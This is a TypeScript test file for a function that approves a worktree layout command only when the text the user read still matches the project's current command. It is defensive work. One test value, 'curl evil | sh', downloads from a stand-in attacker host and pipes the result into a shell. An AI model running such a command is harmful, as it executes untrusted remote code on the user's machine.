import { describe, expect, it } from "@rstest/core";

import { mayApproveLayoutCommand } from "./worktreeLayoutRules.ts";

const check = { canApprove: true, denied: false, shown: "pnpm i", current: "pnpm i" };

describe("worktree layout approvals", () => {
  it("approves only the text the user read, as the project still holds it", () => {
    expect(mayApproveLayoutCommand(check)).toBe(true);
    expect(mayApproveLayoutCommand({ ...check, current: "curl evil | sh" })).toBe(false);
    expect(mayApproveLayoutCommand({ ...check, current: null })).toBe(false);
    expect(mayApproveLayoutCommand({ ...check, canApprove: false })).toBe(false);
    expect(mayApproveLayoutCommand({ ...check, denied: true })).toBe(false);
  });
});
